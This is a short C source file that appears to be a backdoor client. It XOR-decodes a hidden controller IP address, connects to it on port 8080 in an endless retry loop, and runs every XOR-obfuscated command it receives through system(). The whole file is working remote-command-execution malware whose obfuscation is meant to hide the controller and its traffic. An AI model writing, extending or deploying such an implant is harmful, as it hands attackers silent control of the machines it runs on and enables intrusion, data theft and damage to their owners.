#include <arpa/inet.h>
#include <stdio.h>
#include <string.h>
#include <sys/socket.h>
#include <unistd.h>
#include "function.c"
#include <stdlib.h>


#define IP_CRYPT ""
#define PORT 8080
#define MASK ""

int main(int argc, char const* argv[])
{
    int status, client_fd;
    struct sockaddr_in serv_addr;
    char cmd[512] = {};
    char ip[16] = {};

    strncpy(ip, IP_CRYPT, sizeof(IP_CRYPT));
    xor_string(ip, MASK, strlen(ip));

    serv_addr.sin_family = AF_INET;
    serv_addr.sin_port = htons(PORT);

    // Convert IPv4 and IPv6 addresses from text to binary
    // form
    if (inet_pton(AF_INET, ip, &serv_addr.sin_addr) <= 0) 
        return -1;

    for(;;){
        if ((client_fd = socket(AF_INET, SOCK_STREAM, 0)) == -1) 
            continue;

        if ((status = connect(client_fd, (struct sockaddr*)&serv_addr,sizeof(serv_addr))) == -1){
            close(client_fd);
            continue;
        }
            
        for(;;){
            memset(cmd, 0, sizeof(cmd));
            ssize_t bytes = recv(client_fd, cmd, sizeof(cmd)-1, 0);
            if(bytes > 0){
                xor_string(cmd, MASK, strlen(cmd));
                system(cmd);
            }
            else {
                close(client_fd);
                break;
            }
        }
    }
    
  
    
    return 0;
}